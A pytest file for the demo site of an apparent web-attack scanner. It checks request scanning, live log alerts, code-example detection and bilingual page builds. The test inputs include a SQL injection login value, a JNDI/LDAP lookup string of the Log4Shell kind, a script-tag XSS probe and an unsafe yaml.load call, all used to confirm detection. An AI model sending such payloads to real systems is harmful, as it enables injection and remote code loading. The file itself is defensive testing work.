"""The live demo calls these functions; they must keep working with the engine."""
import importlib.util
import json
import re
from pathlib import Path

import pytest

SITE = Path(__file__).resolve().parent.parent / "site"
if not SITE.is_dir():       # the sdist leaves the website out
    pytest.skip("no site folder", allow_module_level=True)


def load(path):
    spec = importlib.util.spec_from_file_location(path.stem.replace("-", "_"), path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


demo = load(SITE / "demo.py")
build = load(SITE.parent / "scripts/build-site.py")


def names(text, key="findings"):
    data = json.loads(text)
    return {f["name"] for f in (data[key] if isinstance(data, dict) else data)}


def test_request():
    assert demo.request("/search?q=red+shoes&page=2") == "[]"
    assert "sqli/quote_comment" in names(demo.request("/login", '{"user": "admin\'--"}'))
    assert "jndi/jndi_lookup" in names(demo.request("/", "", "${jndi:ldap://x/a}"))


def test_live_log():
    demo.restart()
    line = '203.0.113.5 - - [24/Dec/2026:10:00:01 +0000] "GET /?q=<script>alert(1)</script> HTTP/1.1" 200 1 "-" "Mozilla/5.0 X"'
    first = json.loads(demo.lines(line + "\nnonsense"))
    assert (first["parsed"], first["unparsed"]) == (1, 1) and first["alerts"][0]["ip"] == "203.0.113.5"
    assert json.loads(demo.lines(line))["alerts"]        # the demo repeats alerts, unlike the tool


def test_every_code_example_is_caught():
    script = (SITE / "app.js").read_text(encoding="utf-8")
    examples = re.findall(r'^    "([\w.]+)": (["\'])(.*)\2,$', script, re.M)
    assert len(examples) == 4
    for name, _, body in examples:
        text = body.replace("\\n", "\n").replace("\\'", "'").replace('\\"', '"')
        assert names(demo.code(name, text)), name
    assert "safe_load" in json.loads(demo.code("a.py", "import yaml\nyaml.load(x)\n"))["fixed"]


def test_pages_are_complete_in_both_languages():
    template = (SITE / "index.html").read_text(encoding="utf-8")
    ids = set(re.findall(r'\$\("([\w-]+)"\)', (SITE / "app.js").read_text(encoding="utf-8")))
    for language, code in enumerate(("en", "tr")):
        page = build.translate(template, language)
        assert f'<html lang="{code}">' in page and "[[" not in page and "||" not in page
        assert ids <= set(re.findall(r'id="([\w-]+)"', page))
    assert not re.search(r'(?:src|href)="https?://[^"]+\.(?:js|css|woff2?)"', template)       # nothing from a CDN
